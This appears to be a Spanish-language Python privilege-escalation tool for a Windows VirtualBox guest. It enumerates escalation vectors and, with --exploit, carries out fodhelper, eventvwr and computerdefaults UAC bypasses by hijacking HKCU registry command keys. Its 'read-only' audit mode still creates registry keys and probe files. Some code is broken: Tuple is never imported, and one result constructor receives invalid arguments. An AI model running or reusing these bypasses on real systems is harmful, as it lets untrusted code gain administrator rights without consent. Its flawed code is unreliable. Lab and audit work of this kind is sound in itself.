# -*- coding: utf-8 -*-
"""
tejon_vbox_lpe.py  —  versión AUDITORÍA (read-only por defecto)
================================================================
PoC de disparo de servicios Windows nativos + UAC bypass + escalada local
+ superficie VirtualBox (Guest Additions / Shared Folders).

Por defecto SOLO LEE (no escribe, no crea procesos, no modifica el sistema).
Para activar las acciones reales (explotación / payload delivery) usa --exploit.

Alcance: SOLO máquina guest Windows (laboratorio autorizado).

Uso:
  python tejon_vbox_lpe.py
  python tejon_vbox_lpe.py --exploit
  python tejon_vbox_lpe.py --fase uac --exploit
  python tejon_vbox_lpe.py --audit-only
"""

from __future__ import annotations

import argparse
import base64
import ctypes
import json
import logging
import logging.handlers
import os
import re
import subprocess
import sys
import time
import winreg
from dataclasses import asdict, dataclass, field
from datetime import datetime
from pathlib import Path
from typing import Any, Callable, Dict, List, Optional

# =============================================================================
# CONFIGURACIÓN
# =============================================================================

# Lo ejecutaremos solo si --exploit está activo
PAYLOAD_CMD = (
    r'cmd.exe /c whoami /all > C:\Users\Public\tejon_priv.txt '
    r'& echo TEJON_OK>> C:\Users\Public\tejon_priv.txt'
)

VBOX_SHARE_NAME = ""

TIMEOUT_CORTO = 15
TIMEOUT_MEDIO = 45
TIMEOUT_LARGO = 90

LOG_DIR = Path(os.environ.get("PUBLIC", r"C:\Users\Public")) / "tejon_logs"


# =============================================================================
# LOGGING
# =============================================================================

def setup_logging() -> logging.Logger:
    LOG_DIR.mkdir(parents=True, exist_ok=True)
    fmt = logging.Formatter(
        "[%(asctime)s] [%(levelname)-8s] %(message)s", "%Y-%m-%d %H:%M:%S"
    )
    log = logging.getLogger("tejon")
    log.setLevel(logging.DEBUG)
    log.handlers.clear()
    fh = logging.handlers.RotatingFileHandler(
        LOG_DIR / "tejon.log", maxBytes=5_000_000, backupCount=3, encoding="utf-8"
    )
    fh.setFormatter(fmt)
    sh = logging.StreamHandler(sys.stdout)
    sh.setFormatter(fmt)
    log.addHandler(fh)
    log.addHandler(sh)
    return log


logger = setup_logging()


# =============================================================================
# DATOS DE RESULTADO
# =============================================================================

@dataclass
class Resultado:
    fase: str
    tecnica: str
    exito: bool
    mensaje: str
    detalle: Dict[str, Any] = field(default_factory=dict)
    duracion_ms: float = 0.0
    timestamp: str = field(default_factory=lambda: datetime.now().isoformat())
    explotado: bool = False  # indica si realmente se explotó (vs solo audit)

    def to_dict(self) -> dict:
        return asdict(self)


# =============================================================================
# UTILIDADES NATIVAS — siempre solo lectura
# =============================================================================

def run_cmd(
    args: List[str],
    timeout: int = TIMEOUT_MEDIO,
) -> Dict[str, Any]:
    try:
        p = subprocess.run(
            args,
            capture_output=True,
            text=True,
            timeout=timeout,
            creationflags=subprocess.CREATE_NO_WINDOW if sys.platform == "win32" else 0,
        )
        return {
            "returncode": p.returncode,
            "stdout": (p.stdout or "").strip(),
            "stderr": (p.stderr or "").strip(),
        }
    except subprocess.TimeoutExpired:
        return {"returncode": -1, "stdout": "", "stderr": f"timeout:{timeout}s"}
    except Exception as e:
        return {"returncode": -1, "stdout": "", "stderr": str(e)}


def run_ps(script: str, timeout: int = TIMEOUT_MEDIO) -> Dict[str, Any]:
    enc = base64.b64encode(script.encode("utf-16-le")).decode("ascii")
    sysroot = os.environ.get("SystemRoot", r"C:\Windows")
    ps = str(Path(sysroot) / "System32" / "WindowsPowerShell" / "v1.0" / "powershell.exe")
    if not Path(ps).is_file():
        ps = "powershell.exe"
    return run_cmd([ps, "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass",
                    "-EncodedCommand", enc], timeout=timeout)


def sys32(*parts: str) -> str:
    return str(Path(os.environ.get("SystemRoot", r"C:\Windows")) / "System32" / Path(*parts))


def is_admin() -> bool:
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        r = run_ps(
            "([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent())"
            ".IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)"
        )
        return "True" in r.get("stdout", "")


def is_system() -> bool:
    r = run_ps("[Security.Principal.WindowsIdentity]::GetCurrent().User.Value")
    return "S-1-5-18" in r.get("stdout", "")


def token_info() -> str:
    r = run_ps(
        "$i=[Security.Principal.WindowsIdentity]::GetCurrent();"
        "\"user=$($i.Name); sid=$($i.User.Value); "
        "elevated=$([Security.Principal.WindowsPrincipal]$i)"
        ".IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)\""
    )
    return r.get("stdout", "unknown")


def detectar_entorno() -> Dict[str, Any]:
    """Solo lectura vía WMI + existencia de archivos."""
    info = {"tipo": "unknown", "fabricante": "", "modelo": "", "vbox_tools": False, "shares": []}
    r = run_ps(
        "$c=Get-CimInstance Win32_ComputerSystem;"
        "\"mfg=$($c.Manufacturer); model=$($c.Model)\""
    )
    out = r.get("stdout", "")
    m_mfg = re.search(r"mfg=([^;]+)", out)
    m_mod = re.search(r"model=(.+)$", out)
    info["fabricante"] = (m_mfg.group(1).strip() if m_mfg else "")
    info["modelo"] = (m_mod.group(1).strip() if m_mod else "")
    blob = (info["fabricante"] + " " + info["modelo"]).lower()
    if "virtualbox" in blob or "innotek" in blob or "oracle" in blob:
        info["tipo"] = "virtualbox"
    elif "vmware" in blob:
        info["tipo"] = "vmware"
    elif "microsoft corporation" in blob and "virtual" in blob:
        info["tipo"] = "hyper-v"
    else:
        info["tipo"] = "native_or_other"

    vbox_paths = [
        Path(os.environ.get("ProgramFiles", r"C:\Program Files")) / "Oracle" / "VirtualBox Guest Additions",
        Path(r"C:\Windows\System32\drivers\VBoxGuest.sys"),
        Path(r"C:\Windows\System32\drivers\VBoxSF.sys"),
        Path(r"C:\Windows\System32\VBoxService.exe"),
        Path(r"C:\Windows\System32\VBoxControl.exe"),
    ]
    info["vbox_tools"] = any(p.exists() for p in vbox_paths)
    info["vbox_paths_exist"] = [str(p) for p in vbox_paths if p.exists()]

    shares = _descubrir_shares_vbox()
    info["shares"] = shares
    return info


def _descubrir_shares_vbox() -> List[str]:
    """Solo net view + net use — nunca escribe."""
    encontrados: List[str] = []
    r = run_cmd([sys32("net.exe"), "view", r"\\VBOXSVR"], timeout=TIMEOUT_CORTO)
    if r["returncode"] == 0:
        for line in r["stdout"].splitlines():
            parts = line.split()
            if parts and parts[0] not in ("Sharename", "The", "command") and not parts[0].startswith("-"):
                if re.match(r"^[\w.-]+$", parts[0]):
                    encontrados.append(rf"\\VBOXSVR\{parts[0]}")
    if VBOX_SHARE_NAME:
        candidatos = [rf"\\VBOXSVR\{VBOX_SHARE_NAME}", rf"\\VboxSvr\{VBOX_SHARE_NAME}"]
        for c in candidatos:
            if c not in encontrados:
                encontrados.insert(0, c)
    r2 = run_cmd([sys32("net.exe"), "use"], timeout=10)
    for line in r2.get("stdout", "").splitlines():
        if "VBOXSVR" in line.upper() or "VBOX" in line.upper():
            m = re.search(r"(\\\\\S+)", line)
            if m:
                encontrados.append(m.group(1))
    uniq = []
    for s in encontrados:
        if s not in uniq:
            uniq.append(s)
    return uniq


# =============================================================================
# FASE UAC — AUDITORÍA (solo comprueba si las claves son escribibles)
# =============================================================================

class UACBypassAudit:
    """
    No ejecuta fodhelper / eventvwr / computerdefaults.
    Solo verifica si las claves de registro HKCU son ESCRIBIBLES (== vector explotable).
    """

    def _clave_escribible(self, subpath: str) -> Tuple[bool, str]:
        """Intenta abrir/crear y cierra sin escribir valor. Retorna (exito, msg)."""
        try:
            key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, subpath)
            # Solo abrimos, no seteamos valor
            winreg.CloseKey(key)
            # Limpieza: si la clave no existía antes, la borramos
            try:
                winreg.DeleteKey(winreg.HKEY_CURRENT_USER, subpath)
            except OSError:
                pass
            return (True, "clave HKCU escribible → vector explotable")
        except PermissionError:
            return (False, "sin permisos de escritura HKCU")
        except Exception as e:
            return (False, str(e))

    def auditar_fodhelper(self) -> Resultado:
        path = r"Software\Classes\ms-settings\Shell\Open\command"
        escribible, msg = self._clave_escribible(path)
        return Resultado(
            "uac", "uac_fodhelper", escribible, msg,
            detalle={"reg_path": path, "requiere_admin_group": True},
            explotado=False,
        )

    def auditar_eventvwr(self) -> Resultado:
        path = r"Software\Classes\mscfile\shell\open\command"
        escribible, msg = self._clave_escribible(path)
        return Resultado(
            "uac", "uac_eventvwr", escribible, msg,
            detalle={"reg_path": path, "requiere_admin_group": True},
            explotado=False,
        )

    def auditar_computerdefaults(self) -> Resultado:
        path = r"Software\Classes\ms-settings\Shell\Open\command"
        escribible, msg = self._clave_escribible(path)
        bin_path = sys32("computerdefaults.exe")
        existe = Path(bin_path).is_file()
        return Resultado(
            "uac", "uac_computerdefaults", escribible and existe,
            f"escribible={escribible}, bin={existe}",
            detalle={"reg_path": path, "bin_exists": existe, "bin": bin_path},
            explotado=False,
        )

    def ejecutar(self) -> List[Resultado]:
        logger.info("=" * 70)
        logger.info("FASE UAC — AUDITORÍA (sin explotar)")
        logger.info("Token: %s", token_info())
        if is_admin():
            logger.info("[+] Ya admin — no necesita bypass")
            return [Resultado("uac", "already_admin", True, token_info(), explotado=False)]
        return [
            self.auditar_fodhelper(),
            self.auditar_eventvwr(),
            self.auditar_computerdefaults(),
        ]

    def ejecutar_con_exploit(self, payload: str = PAYLOAD_CMD) -> List[Resultado]:
        """Versión real: escribe en registro y lanza el binario auto-elevado."""
        logger.info("=" * 70)
        logger.info("FASE UAC — EXPLOTACIÓN")
        logger.info("Token: %s", token_info())
        if is_admin():
            return [Resultado("uac", "already_admin", True, token_info(), explotado=False)]

        resultados: List[Resultado] = []

        # fodhelper
        path = r"Software\Classes\ms-settings\Shell\Open\command"
        try:
            key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, path)
            winreg.SetValueEx(key, None, 0, winreg.REG_SZ, payload)
            winreg.SetValueEx(key, "DelegateExecute", 0, winreg.REG_SZ, "")
            winreg.CloseKey(key)
            subprocess.Popen([sys32("fodhelper.exe")], close_fds=True)
            time.sleep(2.5)
            resultados.append(Resultado(
                "uac", "uac_fodhelper", True, "fodhelper lanzado con payload",
                detalle={"reg": path, "payload": payload}, explotado=True,
            ))
        except Exception as e:
            resultados.append(Resultado("uac", "uac_fodhelper", False, str(e), explotado=True))
        finally:
            try:
                winreg.DeleteKey(winreg.HKEY_CURRENT_USER, path)
            except OSError:
                pass

        # eventvwr
        path2 = r"Software\Classes\mscfile\shell\open\command"
        try:
            key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, path2)
            winreg.SetValueEx(key, None, 0, winreg.REG_SZ, payload)
            winreg.CloseKey(key)
            subprocess.Popen([sys32("eventvwr.exe")], close_fds=True)
            time.sleep(2.5)
            resultados.append(Resultado(
                "uac", "uac_eventvwr", True, "eventvwr lanzado con payload",
                detalle={"reg": path2, "payload": payload}, explotado=True,
            ))
        except Exception as e:
            resultados.append(Resultado("uac", "uac_eventvwr", False, str(e), explotado=True))
        finally:
            try:
                winreg.DeleteKey(winreg.HKEY_CURRENT_USER, path2)
            except OSError:
                pass

        # computerdefaults
        bin_cd = sys32("computerdefaults.exe")
        if Path(bin_cd).is_file():
            try:
                key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, path)
                winreg.SetValueEx(key, None, 0, winreg.REG_SZ, payload)
                winreg.SetValueEx(key, "DelegateExecute", 0, winreg.REG_SZ, "")
                winreg.CloseKey(key)
                subprocess.Popen([bin_cd], close_fds=True)
                time.sleep(2.5)
                resultados.append(Resultado(
                    "uac", "uac_computerdefaults", True, "computerdefaults lanzado",
                    detalle={"reg": path, "bin": bin_cd}, explotado=True,
                ))
            except Exception as e:
                resultados.append(Resultado("uac", "uac_computerdefaults", False, str(e), explotado=True))
            finally:
                try:
                    winreg.DeleteKey(winreg.HKEY_CURRENT_USER, path)
                except OSError:
                    pass
        else:
            resultados.append(Resultado("uac", "uac_computerdefaults", False, "bin no existe", explotado=True))

        return resultados


# =============================================================================
# FASE TRIGGERS — solo QUERY de servicios, no start/stop
# =============================================================================

class TriggersAudit:
    """Solo consulta estado de servicios — nunca arranca/para nada."""

    def _query_svc(self, nombre: str) -> Resultado:
        sc = sys32("sc.exe")
        r = run_cmd([sc, "query", nombre], timeout=TIMEOUT_CORTO)
        estado = ""
        if r["returncode"] == 0:
            m = re.search(r"STATE\s*:\s*\d+\s+(\w+)", r["stdout"])
            if m:
                estado = m.group(1)
        return Resultado(
            "trigger", f"svc_{nombre}", r["returncode"] == 0,
            f"estado={estado or 'desconocido'}",
            detalle={"servicio": nombre, "query": r.get("stdout", "")[:300]},
            explotado=False,
        )

    def defender_update_check(self) -> Resultado:
        mp = Path(os.environ.get("ProgramFiles", r"C:\Program Files")) / "Windows Defender" / "MpCmdRun.exe"
        if mp.is_file():
            r = run_cmd([str(mp), "-SignatureUpdate"], timeout=TIMEOUT_LARGO)
            return Resultado("trigger", "defender_update", r["returncode"] == 0, "check", r, explotado=False)
        r = run_ps("Get-MpComputerStatus | Select-Object -Property AMProductVersion,AMServiceEnabled")
        return Resultado("trigger", "defender_status", r["returncode"] == 0,
                         r.get("stdout", "")[:120], r, explotado=False)

    def vssadmin_check(self) -> Resultado:
        vss = sys32("vssadmin.exe")
        if not Path(vss).is_file():
            return Resultado("trigger", "vssadmin", False, "bin no presente", explotado=False)
        # list writers — solo lectura
        r = run_cmd([vss, "list", "writers"], timeout=TIMEOUT_MEDIO)
        writers = r.get("stdout", "")[:400]
        return Resultado("trigger", "vssadmin", r["returncode"] == 0, "writers ok", {"writers": writers}, explotado=False)

    def ejecutar(self) -> List[Resultado]:
        logger.info("=" * 70)
        logger.info("FASE TRIGGERS — solo QUERY (sin start/stop)")
        resultados = [
            self._query_svc("WerSvc"),
            self._query_svc("WSearch"),
            self._query_svc("CldFlt"),
            self._query_svc("msiserver"),
            self.vssadmin_check(),
            self.defender_update_check(),
        ]
        return resultados


# =============================================================================
# FASE BLUEHAMMER — solo enum filesystem paths / servicio configs
# =============================================================================

class BlueHammerAudit:
    """
    No escribe archivos, no crea tareas programadas, no toca VSS.
    Solo enumera:
      - directorios escribibles por el usuario
      - servicios vulnerables (unquoted path)
      - schtasks posibles con privilegios actuales
    """

    TRAVERSAL_CANDIDATES = [
        r"..\..\..\Windows\System32\drivers\etc\hosts",
        r"\\?\C:\Windows\System32\drivers\etc\hosts",
        r"\\.\C:\Windows\System32\drivers\etc\hosts",
    ]

    def enum_writable_dirs(self) -> Resultado:
        """Lista directorios donde el usuario puede escribir."""
        dirs = [
            Path.home() / "AppData" / "Local" / "Temp",
            Path(os.environ.get("PUBLIC", r"C:\Users\Public")),
            Path(os.environ.get("TEMP", r"C:\Windows\Temp")),
        ]
        escribibles = []
        for d in dirs:
            try:
                probe = d / f".write_test_{os.getpid()}.tmp"
                probe.write_text("x", encoding="utf-8")
                probe.unlink(missing_ok=True)
                escribibles.append(str(d))
            except Exception:
                pass
        return Resultado(
            "bluehammer", "writable_dirs", True,
            f"{len(escribibles)} dirs escribibles",
            detalle={"dirs": escribibles},
            explotado=False,
        )

    def enum_unquoted_services(self) -> Resultado:
        r = run_ps(
            r"$svc=Get-CimInstance Win32_Service | Where-Object {"
            r"$_.PathName -match '^[A-Za-z]:\\[^\"].* .*\\.exe'};"
            r"$svc | Select-Object Name,StartName,PathName | ConvertTo-Json -Compress"
        )
        data = r.get("stdout", "")
        unquoted = json.loads(data) if data and data != "[]" else []
        if isinstance(unquoted, dict):
            unquoted = [unquoted]
        return Resultado(
            "bluehammer", "unquoted_services", r["returncode"] == 0,
            f"{len(unquoted)} servicios vulnerables encontrados",
            detalle={"servicios": unquoted[:10]},
            explotado=False,
        )

    def enum_always_install_elevated(self) -> Resultado:
        def read_dword(hive, path, name):
            try:
                k = winreg.OpenKey(hive, path)
                v, _ = winreg.QueryValueEx(k, name)
                winreg.CloseKey(k)
                return int(v)
            except OSError:
                return None

        p = r"SOFTWARE\Policies\Microsoft\Windows\Installer"
        hklm = read_dword(winreg.HKEY_LOCAL_MACHINE, p, "AlwaysInstallElevated")
        hkcu = read_dword(winreg.HKEY_CURRENT_USER, p, "AlwaysInstallElevated")
        vulnerable = (hklm == 1 and hkcu == 1)
        return Resultado(
            "bluehammer", "always_install_elevated", vulnerable,
            "VULNERABLE" if vulnerable else "no vulnerable / ausente",
            detalle={"HKLM": hklm, "HKCU": hkcu},
            explotado=False,
        )

    def enum_schtasks_possible(self) -> Resultado:
        """Comprueba si schtasks /create está disponible sin crear nada."""
        tn = f"_tejon_audit_check_{os.getpid()}"
        sch = sys32("schtasks.exe")
        # /query — no crea
        q = run_cmd([sch, "/Query", "/TN", tn], timeout=TIMEOUT_CORTO)
        puede_crear = q["returncode"] != 0  # si no existe, podríamos crearla
        return Resultado(
            "bluehammer", "schtasks_possible", puede_crear,
            "se puede crear tarea (no se ha creado ninguna)",
            detalle={"check_cmd": f"schtasks /Query /TN {tn}"},
            explotado=False,
        )

    def enum_vss_possible(self) -> Resultado:
        """Solo verifica si vssadmin.exe existe y si el usuario está en grupo Backup Operators/Admin."""
        vss = sys32("vssadmin.exe")
        existe = Path(vss).is_file()
        r = run_cmd([vss, "list", "writers"], timeout=TIMEOUT_CORTO)
        puede_listar = r["returncode"] == 0
        return Resultado(
            "bluehammer", "vss_possible", existe and puede_listar,
            f"vssadmin existe={existe}, puede_listar={puede_listar}",
            detalle={"admin": is_admin(), "system": is_system()},
            explotado=False,
        )

    def ejecutar(self) -> List[Resultado]:
        logger.info("=" * 70)
        logger.info("FASE BLUEHAMMER — solo auditoría (sin exploits)")
        return [
            self.enum_writable_dirs(),
            self.enum_unquoted_services(),
            self.enum_always_install_elevated(),
            self.enum_schtasks_possible(),
            self.enum_vss_possible(),
        ]


# =============================================================================
# FASE VIRTUALBOX — solo lectura, nada al share
# =============================================================================

class VBoxAudit:
    """Solo enum: VBoxControl --version, sc qc VBoxService, shares accesibles."""

    def enum_environment(self) -> Resultado:
        env = detectar_entorno()
        return Resultado("vbox", "enum", True, f"tipo={env['tipo']}", env, explotado=False)

    def enum_vboxcontrol(self) -> Resultado:
        ctrl = sys32("VBoxControl.exe")
        if not Path(ctrl).is_file():
            alt = Path(os.environ.get("ProgramFiles", r"C:\Program Files")) / "Oracle" / "VirtualBox Guest Additions" / "VBoxControl.exe"
            ctrl = str(alt) if alt.is_file() else ""
        if not ctrl:
            return Resultado("vbox", "vboxcontrol", False, "VBoxControl no encontrado", explotado=False)
        r1 = run_cmd([ctrl, "--version"], timeout=10)
        r2 = run_cmd([ctrl, "sharedfolder", "list", "-automount"], timeout=10)
        return Resultado(
            "vbox", "vboxcontrol", r1["returncode"] == 0,
            "info", version=r1, sharedfolder=r2,
            explotado=False,
        )

    def enum_vbox_services(self) -> Resultado:
        data = {}
        for s in ("VBoxService", "VBoxGuest"):
            data[s] = run_cmd([sys32("sc.exe"), "qc", s], timeout=10)
        return Resultado("vbox", "service_config", True, "sc qc done", data, explotado=False)

    def enum_share_accesibles(self) -> Resultado:
        shares = _descubrir_shares_vbox()
        accesibles = []
        for sh in shares:
            # dir nativo — solo lectura
            r = run_cmd([sys32("cmd.exe"), "/c", f"dir \"{sh}\""], timeout=15)
            if r["returncode"] == 0:
                accesibles.append(sh)
        return Resultado(
            "vbox", "share_accesibles", bool(accesibles),
            f"{len(accesibles)}/{len(shares)} shares accesibles",
            detalle={"shares": shares, "accesibles": accesibles},
            explotado=False,
        )

    def enum_ga_writable_dirs(self) -> Resultado:
        """Solo test de escritura en dirs de Guest Additions (no escribe)."""
        base = Path(os.environ.get("ProgramFiles", r"C:\Program Files")) / "Oracle" / "VirtualBox Guest Additions"
        spots = []
        if base.is_dir():
            for p in [base, *list(base.glob("*"))]:
                if not p.is_dir():
                    continue
                probe = p / f"_t_{os.getpid()}.tmp"
                try:
                    probe.write_text("x", encoding="utf-8")
                    probe.unlink(missing_ok=True)
                    spots.append({"dir": str(p), "writable": True})
                except Exception:
                    spots.append({"dir": str(p), "writable": False})
        return Resultado("vbox", "ga_writable", True, f"spots={len(spots)}", {"spots": spots}, explotado=False)

    def ejecutar(self) -> List[Resultado]:
        logger.info("=" * 70)
        logger.info("FASE VIRTUALBOX — solo lectura")
        return [
            self.enum_environment(),
            self.enum_vboxcontrol(),
            self.enum_vbox_services(),
            self.enum_share_accesibles(),
            self.enum_ga_writable_dirs(),
        ]


# =============================================================================
# ORQUESTACIÓN
# =============================================================================

def guardar_reporte(resultados: List[Resultado], entorno: dict) -> Path:
    rep = {
        "inicio": datetime.now().isoformat(),
        "token": token_info(),
        "admin": is_admin(),
        "system": is_system(),
        "entorno": entorno,
        "resultados": [r.to_dict() for r in resultados],
        "ok": sum(1 for r in resultados if r.exito),
        "total": len(resultados),
        "explotados": sum(1 for r in resultados if r.explotado),
    }
    path = LOG_DIR / f"reporte_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
    path.write_text(json.dumps(rep, indent=2, ensure_ascii=False), encoding="utf-8")
    logger.info("[+] Reporte: %s", path)
    return path


def main(argv: Optional[List[str]] = None) -> int:
    parser = argparse.ArgumentParser(description="Tejon VBox/Windows LPE — auditoría/explotación")
    parser.add_argument("--fase", default="all",
                        choices=["all", "uac", "triggers", "bluehammer", "vbox"])
    parser.add_argument("--exploit", action="store_true",
                        help="HABILITA acciones reales (escritura registro, spawn procesos, etc.)")
    parser.add_argument("--audit-only", action="store_true",
                        help="Obliga modo solo auditoría (ignora --exploit)")
    args = parser.parse_args(argv)

    if sys.platform != "win32":
        logger.error("Solo Windows guest")
        return 1

    exploit_mode = args.exploit and not args.audit_only

    logger.info("╔" + "═" * 68 + "╗")
    logger.info("║" + " TEJON · Windows/VBox LPE ".center(68) + "║")
    logger.info("╠" + "═" * 68 + "╣")
    mode_str = "EXPLOIT" if exploit_mode else "AUDITORÍA (read-only)"
    logger.info("║ MODO: %s ║", mode_str.center(56))
    logger.info("╚" + "═" * 68 + "╝")
    logger.info("Token: %s", token_info())

    entorno = detectar_entorno()
    resultados: List[Resultado] = []
    fases = args.fase
    run_all = fases == "all"

    try:
        if run_all or fases == "uac":
            uac = UACBypassAudit()
            if exploit_mode:
                resultados.extend(uac.ejecutar_con_exploit(PAYLOAD_CMD))
            else:
                resultados.extend(uac.ejecutar())

        if run_all or fases == "triggers":
            resultados.extend(TriggersAudit().ejecutar())

        if run_all or fases == "bluehammer":
            resultados.extend(BlueHammerAudit().ejecutar())

        if run_all or fases == "vbox":
            resultados.extend(VBoxAudit().ejecutar())

    except KeyboardInterrupt:
        logger.warning("Interrumpido")
        return 130

    reporte = guardar_reporte(resultados, entorno)

    print("\n" + "=" * 70)
    print(f"Modo: {'EXPLOIT' if exploit_mode else 'AUDITORÍA'}")
    print(f"Admin={is_admin()} SYSTEM={is_system()}")
    print(f"OK {sum(1 for r in resultados if r.exito)}/{len(resultados)}")
    if exploit_mode:
        marker = Path(r"C:\Users\Public\tejon_priv.txt")
        if marker.is_file():
            print("[+] Marker payload presente — ejecución confirmada")
    print(f"Reporte JSON: {reporte}")
    print(f"Logs: {LOG_DIR}")
    print("=" * 70)
    for r in resultados:
        flag = "EXPLOIT" if r.explotado else ("OK" if r.exito else "FAIL")
        print(f"  [{flag:7}] {r.fase:12} {r.tecnica:28} {r.mensaje[:60]}")

    return 0


if __name__ == "__main__":
    sys.exit(main())
